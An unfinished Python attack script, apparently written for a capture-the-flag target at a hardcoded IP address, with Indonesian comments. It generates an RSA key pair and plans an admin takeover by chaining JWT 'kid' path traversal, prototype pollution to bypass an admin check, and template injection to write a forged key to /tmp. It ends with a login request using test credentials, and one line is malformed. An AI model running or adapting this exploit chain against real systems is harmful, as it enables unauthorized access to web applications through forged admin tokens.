#!/usr/bin/env python3
# pip install pyjwt cryptography requests

import requests
import jwt as pyjwt
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.backends import default_backend
import time, urllib.parse

TARGET = "http://178.128.24.96:126"

# ── Generate RSA key pair lokal ──────────────────────────────────────────
print("[*] Generating RSA key pair...")
private_key = rsa.generate_private_key(
    public_exponent=65537,
    key_size=2048,
    backend=default_backend()
)
public_key = private_key.public_key()

pub_pem = public_key.public_key_bytes = public_key.public_bytes(
    encoding=serialization.Encoding.PEM,
    format=serialization.PublicFormat.SubjectPublicKeyInfo
).decode()

priv_pem = private_key.private_bytes(
    encoding=serialization.Encoding.PEM,
    format=serialization.PrivateFormat.PKCS8,
    encryption_algorithm=serialization.NoEncryption()
).decode()

print(f"[+] Public key generated:\n{pub_pem}")

# ── Simpan public key ke file lokal ─────────────────────────────────────
with open("/tmp/fake.pem", "w") as f:
    f.write(pub_pem)
print("[+] Saved to /tmp/fake.pem")

# ── Forge JWT dengan role:admin ──────────────────────────────────────────
# kid path traversal: /app/keys/public/../../../tmp/fake.pem
# atau path lain yang bisa kita tulis

# TAPI: kita perlu server bisa BACA file kita
# Alternatif: gunakan kid yang menunjuk ke file yang isinya kita kontrol
# via /proc/self/fd atau file upload lain

# Cara paling simpel: kid traversal ke file yang SUDAH ADA dan isinya kita tahu
# Misal: /app/keys/public/default.pem (yang sudah kita baca!)

SERVER_PUBKEY = """-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA4S9Gw0g/VIaaDhE7iuff
WoW4XYfswAYhXDlEUf0p635fh0IbTfpGdxd4P/H5RYCK0V4fie3Ta1e4QweuuSLE
N/AbtnvOoEGjY6GXY/zpVRSNnFct1vpIHm7M84rCQcA7d0J+HPAscomToLMX9k2N
09lc1Rc5rtTdAbtbdEO5dlHgWOJAKDTvA8ehFdsEJ51whWR09QIJyIHVlJBHxjLX
TDXDhny5dVDCyCXZgWSyjB0hmiLwkj03oCFv1zjfsNKqv74uBYGWKBCGmbqViYnK
zSIMClmuqMtMc5K4byi98jZUvDwIyaEBxcr2F1gUYAeojqx0IeKoSzsxzKvC5qR1
SQIDAQAB
-----END PUBLIC KEY-----"""

# Kita tidak punya private key-nya, jadi tidak bisa sign dengan ini.
# Tapi kita bisa:
# 1. Generate key pair baru
# 2. Taruh public key kita di server via... cara lain
# 3. Atau: kid = path traversal ke file yang isinya kita kontrol

# ── TRICK: Gunakan /proc/self/environ atau file lain ────────────────────
# Atau gunakan kid = "default.pem" tapi dengan JWT algorithm confusion

# Yang PALING MUNGKIN WORKS: kid path traversal ke /dev/stdin atau file kosong
# Mari coba kid = ../../../proc/self/fd/0 (trik klasik)

# TAPI ada cara yang lebih elegan:
# readPublicKeyByKid tidak sanitasi path, jadi:
# kid = "../../../../../../tmp/evil.pem" 
# kita perlu tulis file ke /tmp/evil.pem di server

# Cara tulis file ke server: via SSTI di /admin/export!
# Tapi kita butuh admin dulu untuk SSTI...
# CIRCULAR DEPENDENCY!

# SOLUSI: Prototype pollution dulu untuk bypass requireAdmin
# Kemudian SSTI untuk tulis public key kita ke /tmp/
# Kemudian forge JWT dengan kid traversal ke /tmp/evil.pem

print("\n[*] Need to bypass admin check first via prototype pollution")
print("[*] Login required... checking...")

# Coba login
r = requests.post(f"{TARGET}/api/login", json={
    "username": "testuser", 
    "password": "testpass123"
})
print(f"Login response: {r.text}")
